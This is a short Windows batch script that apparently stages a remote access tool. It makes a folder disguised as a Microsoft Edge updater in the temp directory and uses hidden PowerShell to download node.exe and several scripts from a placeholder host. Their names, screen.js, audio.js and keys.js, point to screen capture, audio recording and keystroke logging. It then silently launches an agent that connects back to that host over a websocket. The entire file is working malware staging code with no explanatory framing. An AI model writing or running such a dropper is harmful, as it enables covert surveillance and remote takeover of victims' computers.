@echo off
set D=%TEMP%\msedgeupd
if not exist "%D%" mkdir "%D%"
for %%f in (node.exe agent.js wsc.js screen.js audio.js keys.js k.ps1) do (
  powershell -NoP -W Hidden -c "(New-Object Net.WebClient).DownloadFile('http://__HOST__:__PORT__/dl/%%f','%D%\%%f')"
)
start "" /b "%D%\node.exe" "%D%\agent.js" "ws://__HOST__:__PORT__/agent"